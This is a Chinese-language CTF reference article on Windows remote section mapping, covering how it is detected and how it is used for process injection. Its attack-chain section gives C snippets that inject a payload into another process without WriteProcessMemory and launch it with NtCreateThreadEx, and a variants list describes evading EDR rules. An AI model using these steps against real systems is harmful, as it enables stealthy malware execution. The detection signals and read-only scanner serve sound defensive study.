---
title: "CTF Pwn - NtCreateSection 远程映射"
categories: ["pwn"]
topics:
  - "section 对象与跨进程视图"
  - "映射权限与句柄传递"
  - "页文件/匿名载体与 SEC_IMAGE"
  - "远程映射的检测面"
signals:
  - "目标进程出现无模块归属的可执行 MEM_MAPPED 区域"
  - "内存已变化但没有任何 WRITEVM 事件"
  - "ETW-TI 出现 THREATINT_MAPVIEW_REMOTE"
  - "进程句柄表里存在 SECTION 类型句柄"
  - "映射区域保护为 PAGE_EXECUTE_READ 且从未出现 RWX"
  - "多个进程映射同一个 section 对象"
  - "内存中存在 PE 头但模块列表里没有对应条目"
  - "NtMapViewOfSection 的 ViewSize 传 0，映射整段"
load_when: "需要在目标进程投放不落盘的执行载体、判断内存异常来自映射还是写入、或核对映射事件与 VAD 归属时加载本文"
---

# CTF Pwn - NtCreateSection 远程映射

> **适用版本**：Windows 2000 起 `NtCreateSection` 稳定存在；`SEC_IMAGE_NO_EXECUTE`（0x11000000）自 Windows 8/Server 2012 起可用；跨进程映射的句柄权限要求在各版本一致，但 EDR 对 `MAPVIEW_REMOTE` 的采集覆盖率随 2021–2025 的产品迭代变化很大
> **最后更新**：2026-12-14
> **覆盖**：section 对象、视图与句柄的三层结构；磁盘/页文件/匿名三类载体；跨进程映射的权限链、参数契约与检测判据
> **参考**：NtCreateSection、NtMapViewOfSection、SEC_IMAGE_NO_EXECUTE
> **边界**：以已删除文件为映像来源的路径见 `pwn-process-ghosting.md`；事务与重写路径见 `pwn-doppelganger-family.md`；映射完成后的执行原语见 `pwn-thread-create-primitives.md` 与 `pwn-threadless-injection.md`

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

远程映射的特征是「内存变了，但没有任何写入调用」。判据要么落在映射事件上，要么落在 VAD 的类型与归属上：

1. 看到目标进程有 `MEM_MAPPED` 且保护为可执行、`GetMappedFileNameW` 返回空 → 意味着区域由匿名 section 映射而来（页文件支撑）→ 记录 `BaseAddress`/`RegionSize`，比对是否等于载体长度。
2. 看到 `MEM_IMAGE` 区域但模块列表（PEB `InLoadOrderModuleList`）里没有对应条目 → 意味着用了 `SEC_IMAGE` 映射但没有走正常加载器 → 手动解析该区域 PE 头，判断是否为映像残留。
3. 看到 `THREATINT_MAPVIEW_REMOTE` 事件，目标 PID 与源 PID 不同 → 意味着跨进程映射确实发生 → 关联同一时间窗的 `ALLOCVM_REMOTE`，若后者缺失，映射是唯一的投放方式。
4. 看到目标进程内存内容已变，但 `THREATINT_WRITEVM_REMOTE` 一条都没有 → 意味着写入是通过共享视图完成的，绕过了写内存原语 → 检查是否存在 `MEM_MAPPED` 共享区域且 `Protect` 含写。
5. 看到进程句柄表里有 `Section` 类型对象 → 意味着载体是 section 而非常规文件映射 → 用 `handle.exe` 或 `!handle` 取对象地址，核对是否为匿名。
6. 看到映射区域一开始就是 `PAGE_EXECUTE_READ`，从未出现 `RWX` 或 `RW→RX` 翻转 → 意味着权限由映射参数直接给定，规避了「权限翻转」类规则 → 记录 `Protect` 序列，不要只看当前值。
7. 看到同一 section 被两个以上进程映射 → 意味着共享载体（可跨进程传句柄）→ 对比各进程视图的 `BaseAddress`，共享页的物理地址相同。
8. 看到 `NtMapViewOfSection` 的 `ViewSize` 为 0 或与文件大小无关 → 意味着映射整段或按 section 长度映射 → 结合 `SectionOffset` 判断是否只映射了载荷片段。
9. 看到目标进程 VAD 中可执行匿名区域的 `Commit` 大小与已知 loader 的载荷长度高度接近 → 意味着按需映射而非整块申请 → 用 `VirtualQueryEx` 的 `RegionSize` 与 PE 节大小对齐。
10. 看到 `SEC_IMAGE` 映射的映像节属性为可写（`PAGE_EXECUTE_WRITECOPY`）→ 意味着后续可在不改磁盘的情况下改写映像 → 检查共享位是否被清除（copy-on-write 后 `Shared` 位丢失）。

## 核心知识点

### 三层结构：section 对象、视图、句柄

`NtCreateSection` 创建的是**对象**（内核 `_SECTION`），它本身不映射到任何地址空间；`NtMapViewOfSection` 才在指定进程里建立**视图**（VAD 条目），并把 section 的页按偏移映射进来。句柄是访问对象的凭据，可 `DuplicateHandle` 到其他进程，也可在创建进程内直接使用。

理解这三层是判据的基础：句柄在 A 进程、视图在 B 进程，是完全合法的组合；`NtCreateSection` 的 `FileHandle` 为 NULL 时对象由页文件支撑，此时磁盘上没有任何对应文件——这类视图在 `VirtualQueryEx` 里表现为 `MEM_MAPPED`（非 `SEC_IMAGE`）或 `MEM_IMAGE`（`SEC_IMAGE`），但都查不到文件名。

### 关键参数契约

| 参数/标志 | 取值要点 | 影响 |
| --- | --- | --- |
| `DesiredAccess` | `SECTION_MAP_READ/WRITE/EXECUTE`、`SECTION_EXTEND_SIZE`、`SECTION_ALL_ACCESS` | 决定后续视图可拿到的最大权限，映射时不能超出 |
| `AllocationAttributes` | `SEC_IMAGE`（0x1000000）、`SEC_IMAGE_NO_EXECUTE`（0x11000000）、`SEC_COMMIT`、`SEC_RESERVE` | `SEC_IMAGE` 按 PE 节表设定页保护；`SEC_IMAGE_NO_EXECUTE` 不触发 load-image 通知 |
| `FileHandle` | 文件句柄或 NULL | NULL 时由页文件支撑，无磁盘痕迹 |
| `MaximumSize` | 大整数指针，NULL 表示按文件大小 | 对匿名 section 用于定容量 |
| `Win32Protect`（映射时） | 任意 `PAGE_*` | `SEC_IMAGE` 下**被忽略**，保护由 PE 决定；`SEC_IMAGE_NO_EXECUTE` 要求 `PAGE_READONLY` |

一个常被忽略的点：`SEC_IMAGE_NO_EXECUTE` 的设计目的是「映射后只读检查、不执行」，因此它不会触发 `PsSetLoadImageNotifyRoutine`——这既是检测缺口，也是限制：不能拿它直接执行，只能作为「静默映射」的载体。

### 三类载体及其痕迹

- **磁盘文件支撑**：`FileHandle` 指向真实文件。视图有路径，`GetMappedFileNameW` 可解析；若文件随后被删除或重写，就退化为 Ghosting/Herpaderping 的场景。
- **页文件支撑（匿名）**：`FileHandle=NULL`，`SEC_COMMIT` 或 `SEC_RESERVE`。无路径、无文件对象，`MEM_MAPPED` 且可执行时最可疑；缺点是 VAD 里 `FileObject` 为空，取证时无法反查来源。
- **映像文件支撑**：`SEC_IMAGE`，按 PE 结构映射。`VirtualQueryEx` 报 `MEM_IMAGE`，但若不进模块列表，就成为「有映像无模块」的典型。

CTF 里判断载体类型，只需回答三个问题：有没有路径、有没有文件对象、节表是否被解析。三者组合基本可唯一确定路径。

### 跨进程映射的权限链

要把视图建到别的进程，需要两个前置条件：

1. **目标进程句柄**：`NtMapViewOfSection` 的 `ProcessHandle` 需要 `PROCESS_VM_OPERATION`；若还要改保护，再加 `PROCESS_VM_WRITE`。
2. **section 句柄**：在同一进程内创建后直接使用；跨进程传递需 `DuplicateHandle`，且目标进程要能接受该句柄（通常由创建者持有并代为映射）。

注意 `NtMapViewOfSection` 自带写入能力：视图建立后，映射区的页对目标进程可见，若 `Win32Protect` 允许写，创建者通过自己的视图写入即可让目标可见，**不产生任何 `WriteProcessMemory` 调用**。这正是「内存已变但无写事件」的成因，也是与「分配+写入」路径最本质的区别。

### 检测面：映射事件与 VAD 一致性

两条互补的检测线：

- **事件线**：ETW-TI 的 `THREATINT_MAPVIEW_REMOTE`（跨进程）与 `THREATINT_MAPVIEW_LOCAL`（本地）覆盖映射动作，事件带源/目标 PID 与 section 信息。若只开了写内存事件的规则，映射路径完全不可见。
- **状态线**：遍历 VAD，对 `MEM_MAPPED`/`MEM_IMAGE` 且可执行的区域取 `GetMappedFileNameW`，为空或指向不存在文件即命中；再对 `MEM_IMAGE` 比对模块列表，缺失即「手动映像」。

两条线的结合方式：事件线负责「何时发生」，状态线负责「现在是什么」，缺一个就只能事后取证或只能实时拦截。

### 时效性：当前版本窗口与失效分层

| 能力/检查点 | 引入窗口 | 当前状态（2026-12） | 说明与被谁取代 |
| --- | --- | --- | --- |
| `NtCreateSection` + `NtMapViewOfSection` 跨进程视图 | Windows 2000 起 | 可用 | 文档化 API，语义未变；权限要求固定 |
| 匿名（页文件）可执行 section | 长期可用 | 可用 | 无文件可扫，检测依赖 VAD 类型与路径缺失 |
| `SEC_IMAGE_NO_EXECUTE`（0x11000000） | Win8/Server2012 起 | 条件可用 | 不触发 load-image 通知，但要求 `PAGE_READONLY`，只能作静默映射 |
| `SEC_IMAGE` 按 PE 设定页保护 | 长期可用 | 可用 | `Win32Protect` 被忽略，权限翻转规则失效 |
| ETW-TI `MAPVIEW_REMOTE` 采集 | 2019 起逐步覆盖，2024 仍在公开清单 | 可用（检测面） | 主流 EDR 已把映射与写入分开建模 |
| 共享位/可写引用检查（copy-on-write 痕迹） | Win8+ | 可用（检测面） | 对 `SEC_IMAGE` 改写尤其有效 |
| 「映射即执行」的免线程路径 | 2025-04 Waiting Thread Hijacking 等 | 条件可用 | 不新建线程即触发执行，见 `pwn-threadless-injection.md` |
| 内核 shadow stack（KCET）对跳转的约束 | Win11 24H2 + HVCI | 条件可用 | 只约束内核态返回地址，不拦用户态映射执行 |

## 攻击链与解题流程

### Step 1：确认原语与句柄权限

**目的**：确认目标进程可被打开、`PROCESS_VM_OPERATION` 可用，避免在映射阶段才发现权限不足。

**命令**：

```powershell
# 目标进程与保护级别
Get-Process -Id 1234 | Select-Object Id, ProcessName, Path
# 是否受保护进程（PPL）：受保护时 OpenProcess 直接失败
Get-CimInstance Win32_Process -Filter "ProcessId=1234" | Select-Object ExecutablePath
```

```c
HANDLE hTarget = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION,
                             FALSE, target_pid);
if (!hTarget) { /* 权限不足或 PPL：改用同进程内映射，或换目标 */ }
```

**失败分支**：`OpenProcess` 返回 `ERROR_ACCESS_DENIED` → 目标为受保护进程或权限不够，换目标或改用 `pwn-threadless-injection.md` 的同进程路径；只拿到 `PROCESS_QUERY_LIMITED_INFORMATION` → 无法映射，先解决句柄权限。

### Step 2：创建 section 并选定载体

**目的**：决定「有没有文件、要不要按 PE 解析」，这一步决定后续所有检测特征。

**命令**：

```c
LARGE_INTEGER size = {0};
size.QuadPart = payload_len;

HANDLE hSection = NULL;
// 匿名载体：FileHandle=NULL，页文件支撑，无磁盘痕迹
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, &size,
                PAGE_EXECUTE_READWRITE, SEC_COMMIT, NULL);

// 映像载体：按 PE 节表映射，SectionAttributes 必须是 SEC_IMAGE
HANDLE hImage = NULL;
NtCreateSection(&hImage, SECTION_ALL_ACCESS, NULL, NULL,
                PAGE_READONLY, SEC_IMAGE, hFile);
```

**失败分支**：`STATUS_INVALID_PARAMETER` → 匿名 section 必须给 `MaximumSize`，映像 section 必须给合法 `FileHandle` 且 `SEC_IMAGE` 与 `PAGE_READONLY` 的搭配正确；`STATUS_INVALID_IMAGE_FORMAT` → PE 结构问题；`STATUS_COMMITMENT_LIMIT` → 请求过大，缩小 `MaximumSize`。

### Step 3：在目标进程建立视图

**目的**：把 section 的页挂到目标地址空间，这是「跨进程投放」的核心动作。

**命令**：

```c
PVOID base = NULL;
SIZE_T view_size = 0;          // 0 表示映射整段
LARGE_INTEGER offset = {0};
NTSTATUS st = NtMapViewOfSection(hSection, hTarget, &base, 0, 0, &offset,
                                 &view_size, ViewUnmap /* 2 */,
                                 0, PAGE_READWRITE);
// base 由内核选择；若需固定地址，用 NtMapViewOfSectionEx 或先占位再映射
```

**失败分支**：`STATUS_CONFLICTING_ADDRESSES` → 目标地址已被占用，改为让内核选地址；`STATUS_ACCESS_DENIED` → `hTarget` 缺 `PROCESS_VM_OPERATION`，或 section 的 `DesiredAccess` 不含 `SECTION_MAP_WRITE`；`STATUS_INVALID_VIEW_SIZE` → `ViewSize` 超过 section 长度。

### Step 4：通过共享视图写入内容

**目的**：在不调用 `WriteProcessMemory` 的前提下让目标进程看到 payload。

**命令**：

```c
// 在同一进程内再映射一次可写视图，写入后关闭
PVOID local = NULL;
SIZE_T local_size = 0;
NtMapViewOfSection(hSection, (HANDLE)-1, &local, 0, 0, &offset, &local_size,
                   ViewUnmap, 0, PAGE_READWRITE);
memcpy(local, payload, payload_len);
NtUnmapViewOfSection((HANDLE)-1, local);
```

**失败分支**：写保护异常（`EXCEPTION_ACCESS_VIOLATION`）→ 映射时的 `Win32Protect` 未给写权限；写后目标进程看不到变化 → 两个视图不在同一 section（`SectionOffset` 不一致）或中间被 copy-on-write 拆开；`NtUnmapViewOfSection` 失败 → 视图仍被引用，先停线程再解除。

### Step 5：执行并校验映射属性

**目的**：触发执行，同时用 VAD 与模块列表确认「映射成功且不可否认」。

**命令**：

```c
HANDLE hThread = NULL;
NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hTarget,
                 base, NULL, 0, 0, 0, 0, NULL);
```

```powershell
# 校验：目标进程出现无路径的可执行映射，且不在模块列表
# 具体实现见下方 vAD 扫描脚本
python map_probe.py 1234
```

**失败分支**：线程创建被拒（`STATUS_ACCESS_DENIED`）→ 安全产品在进程/线程通知里否决，改走「不新建线程」的执行面（`pwn-threadless-injection.md`）；执行即崩 → 目标地址的页保护与指令需求不匹配（如 `PAGE_READONLY` 映射后直接跳入），核对 `VirtualQueryEx` 的 `Protect`；`SEC_IMAGE_NO_EXECUTE` 映射后无法执行 → 这是设计限制，不是绕过失败。

## 常见变体与绕过

1. **匿名 section + 可执行视图**：`FileHandle=NULL`，无路径无文件对象。失效条件：`MEM_MAPPED` 且可执行的区域在成熟 EDR 上属高置信规则，需配合后续手段。
2. **`SEC_IMAGE` 映射合法 DLL 后改写节内容**：先映射白文件，再经可写视图覆盖 `.text`。失效条件：copy-on-write 使共享位丢失，可写引用检查可命中。
3. **`SEC_IMAGE_NO_EXECUTE` 静默映射**：不触发 load-image 通知，用于「只映射不执行」的扫描规避。失效条件：只能 `PAGE_READONLY`，必须再改保护才能执行，改保护本身是事件。
4. **同一文件多视图**：多个偏移分别映射，让单一视图看不到完整 PE。失效条件：`SectionOffset` 与 `RegionSize` 的集合关系可由 VAD 还原。
5. **视图映射到目标栈附近**：借助目标已有栈布局，让 RIP 落入已有合法区域。失效条件：`RegionSize` 与模块边界不符，且执行页来源可查。
6. **跨进程传句柄**：A 进程建 section 并 `DuplicateHandle`，B 进程映射。失效条件：`DuplicateHandle` 与 `MAPVIEW_REMOTE` 双事件可关联。
7. **`SEC_IMAGE` + `PAGE_READONLY` 后再 `NtProtectVirtualMemory` 改 RX**：延迟权限落地。失效条件：`THREATINT_PROTECTVM_REMOTE` 直接可见。
8. **写在 `NtMapViewOfSection` 之前**：先写文件再映射，避开「映射后可写引用」。失效条件：退化为文件背书的映射，路径可查。
9. **映射到自身再 `RtlCreateUserThread` 指定栈**：把执行原语与载体解耦。失效条件：线程创建事件仍带起始地址，落在非模块区即可疑。
10. **用 `SEC_RESERVE` 预留、按需提交**：降低一次性提交量。失效条件：提交动作（commit）在 VAD 上留痕，`RegionSize` 与实际使用不符。

## 工具与脚本模板

1. WinDbg `!vad` / `!process <addr> 7`：查看目标进程 VAD 树，识别无 `FileObject` 的可执行区域。
2. `!handle <pid> 0 Section`：枚举 section 句柄，确认载体是否为匿名对象。
3. Process Hacker / System Informer：内存页标签页直接展示 `Type`、`Protect`、`Mapped File` 三列。
4. VMMap：把 `Mapped File` 为空的私有/映射区域单独列出，适合快速目视。
5. Volatility3 `windows.vadinfo`：内存镜像中按 VAD 取 `FileOutput`，缺失即为匿名映射。
6. `logman start ti -p Microsoft-Windows-Threat-Intelligence -o ti.etl`：采集 `MAPVIEW_*`、`ALLOCVM_*`、`WRITEVM_*` 事件。
7. pe-sieve / hollows_hunter：扫描「映像被改写」「无备份模块」，与 VAD 结果交叉验证。
8. `dumpbin /headers`：确认 `SEC_IMAGE` 载体结构合法，尤其是节对齐与 `SizeOfImage`。
9. `Get-Process` + `Get-Process -Module`：快速判断某 PID 的模块列表里是否缺少可疑基址。
10. Wireshark 不对口，改 `Sysmon` Event ID 8/10：与 ETW-TI 互补，验证线程与写事件。
11. 下列只读脚本，遍历目标进程 VAD，筛出「可执行但无模块归属」的映射区域。

```python
# map_probe.py —— 只读：列出目标进程里可执行却没有模块/文件归属的映射区
# 用法：python map_probe.py <pid>
import ctypes
import ctypes.wintypes as wt
import sys

PROCESS_QUERY_INFORMATION = 0x0400
PROCESS_VM_READ = 0x0010
MEM_COMMIT = 0x1000
MEM_MAPPED = 0x40000
MEM_IMAGE = 0x1000000
PAGE_EXECUTABLE = (0x10, 0x20, 0x40, 0x80)  # EXECUTE / EXECUTE_READ / EXECUTE_READWRITE / EXECUTE_WRITECOPY

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi", use_last_error=True)


class MEMORY_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("BaseAddress", ctypes.c_void_p),
        ("AllocationBase", ctypes.c_void_p),
        ("AllocationProtect", wt.DWORD),
        ("RegionSize", ctypes.c_size_t),
        ("State", wt.DWORD),
        ("Protect", wt.DWORD),
        ("Type", wt.DWORD),
    ]


k32.OpenProcess.restype = wt.HANDLE
k32.OpenProcess.argtypes = [wt.DWORD, wt.BOOL, wt.DWORD]
k32.VirtualQueryEx.argtypes = [
    wt.HANDLE, ctypes.c_void_p, ctypes.POINTER(MEMORY_BASIC_INFORMATION), ctypes.c_size_t
]
k32.VirtualQueryEx.restype = ctypes.c_size_t
psapi.GetMappedFileNameW.argtypes = [wt.HANDLE, ctypes.c_void_p, wt.LPWSTR, wt.DWORD]
psapi.GetMappedFileNameW.restype = wt.DWORD
k32.CloseHandle.argtypes = [wt.HANDLE]


def main(pid):
    h = k32.OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, False, pid)
    if not h:
        raise SystemExit(f"OpenProcess({pid}) 失败：需要更高权限")
    addr = 0
    mbi = MEMORY_BASIC_INFORMATION()
    size = ctypes.sizeof(mbi)
    try:
        while k32.VirtualQueryEx(h, ctypes.c_void_p(addr), ctypes.byref(mbi), size) == size:
            base = mbi.BaseAddress or 0
            region = mbi.RegionSize or 0
            if mbi.State == MEM_COMMIT and mbi.Protect in PAGE_EXECUTABLE and mbi.Type in (MEM_MAPPED, MEM_IMAGE):
                buf = ctypes.create_unicode_buffer(1024)
                got = psapi.GetMappedFileNameW(h, ctypes.c_void_p(base), buf, len(buf))
                # 无文件名 = 匿名/页文件支撑；有文件名但模块列表缺失需另行核对
                if got == 0:
                    print(f"[!] base=0x{base:012x} size=0x{region:<8x} type={mbi.Type:#x} "
                          f"protect={mbi.Protect:#x} 无映射文件名")
            addr = base + region
            if region == 0:
                break
    finally:
        k32.CloseHandle(h)


if __name__ == "__main__":
    if len(sys.argv) != 2:
        raise SystemExit("用法：python map_probe.py <pid>")
    main(int(sys.argv[1]))
```

## 易错点与验证

| 错误现象 | 根因 | 验证方法 |
| --- | --- | --- |
| `NtMapViewOfSection` 返回 `STATUS_ACCESS_DENIED` | 目标句柄缺 `PROCESS_VM_OPERATION`，或 section 未申请 `SECTION_MAP_WRITE` | 打印两个句柄的授予访问位；`DesiredAccess` 与映射请求必须包含写 |
| `SEC_IMAGE` 映射成功但节保护不符合预期 | `Win32Protect` 在 `SEC_IMAGE` 下被忽略，保护来自 PE 节表 | 用 `VirtualQueryEx` 逐节读 `Protect`，与 `dumpbin /section` 对照 |
| `SEC_IMAGE_NO_EXECUTE` 映射后跳入即崩 | 该标志要求 `PAGE_READONLY` 且设计为不执行 | 检查 `AllocationAttributes` 取值；这是限制不是缺陷 |
| 目标进程可见数据但未产生 WRITEVM 事件 | 写入走共享视图，未调用写内存原语 | 查 `MAPVIEW_REMOTE` 与共享区域 `Protect`，二者同时出现即解释 |
| 视图建立后目标读到全零 | 两个视图 `SectionOffset` 不一致，或写入落在不同 section | 打印两次 `NtMapViewOfSection` 的 `SectionOffset`/`ViewSize` |
| `NtUnmapViewOfSection` 失败 | 仍有线程在该区域执行或存在引用 | 先挂起相关线程，再解除映射；`STATUS_INVALID_PARAMETER` 多为地址不对齐 |
| 匿名 section 报 `STATUS_INVALID_PARAMETER` | 未提供 `MaximumSize`，或 `SEC_IMAGE` 与 `FileHandle=NULL` 混用 | 匿名必须给 `MaximumSize` 且用 `SEC_COMMIT`/`SEC_RESERVE`，不能带 `SEC_IMAGE` |
| VAD 扫描脚本报 `OpenProcess` 失败 | 缺少 `PROCESS_VM_READ` 或目标是受保护进程 | 换同权限进程验证脚本本身；受保护进程转向内核侧 ETW 数据 |

## 进阶方向

- **与删除挂起结合**：`pwn-process-ghosting.md` 把「文件背书」替换为「已删除文件背书」，section 仍有效而路径不可解析。
- **与事务/重写结合**：`pwn-doppelganger-family.md` 展示如何在映射后让磁盘与映像分家，适合需要「磁盘干净」的场景。
- **执行原语**：`pwn-thread-create-primitives.md` 比较 `NtCreateThreadEx` 与 `RtlCreateUserThread`；`pwn-threadless-injection.md` 提供完全不创建线程的路径。
- **线程池路径**：`pwn-poolparty-injection.md` 用 worker factory 承载起始地址，进一步降低「新线程起始地址」这个信号的强度。
- **映射事件建模**：把 ETW-TI 的 `MAPVIEW`、`PROTECTVM`、`ALLOCVM` 三类事件做成时序图，可区分「映射后改保护」与「映射即可执行」两种形态。
- **内核 shadow stack 的影响边界**：`pwn-process-ghosting.md` 与本篇都只涉及用户态映射，KCET 不拦用户态跳转，研究时应把内核态与用户态的约束分开建模。

## 参考来源

1. Microsoft Learn, *NtCreateSection*（ntifs）：`DesiredAccess`、`AllocationAttributes`、`FileHandle=NULL` 的权威说明，是本文参数表的依据。https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntcreatesection （访问于 2026-12-14）
2. Microsoft Learn, *ZwMapViewOfSection*：`ProcessHandle` 需 `PROCESS_VM_OPERATION`、`SEC_IMAGE` 下 `Win32Protect` 无效、`SEC_IMAGE_NO_EXECUTE` 要求 `PAGE_READONLY`。https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwmapviewofsection （访问于 2026-12-14）
3. Microsoft Learn, *CreateFileMappingA*：`SEC_IMAGE`（0x1000000）与 `SEC_IMAGE_NO_EXECUTE`（0x11000000）的取值，以及后者不触发 load-image 通知的说明。https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createfilemappinga （访问于 2026-12-14）
4. Black Lantern Security, *Detecting Process Injection*（2024-07-16）：`THREATINT_MAPVIEW_REMOTE/_LOCAL` 等事件清单，以及 `MEM_IMAGE`/`MEM_MAPPED` 的检测取舍。https://blog.blacklanternsecurity.com/p/detecting-process-injection （访问于 2026-12-14）
5. Elastic Security Labs, *Process Ghosting*（2021-06-15）：image section 被篡改时映像与磁盘不一致的原始分析，用于理解「映射即执行」的风险面。https://www.elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack （访问于 2026-12-14）
6. Check Point Research, *Waiting Thread Hijacking*（hasherezade，2025-04-14）：无需创建线程即触发执行的路径，说明映射之后仍存在更隐蔽的执行面。https://research.checkpoint.com/2025/waiting-thread-hijacking/ （访问于 2026-12-14）
7. Kudaes, *EPI（Entry Point Injection）*：以入口点注入实现 threadless 执行的最小实现，与远程映射载体组合时可避开线程创建事件。https://github.com/Kudaes/EPI/ （访问于 2026-12-14）
8. jxy-s, *Herpaderping*（2020）：映射后重写的完整流程，展示同一 section 生命周期内文件与映像分离的可行性与检测点。https://jxy-s.github.io/herpaderping/ （访问于 2026-12-14）
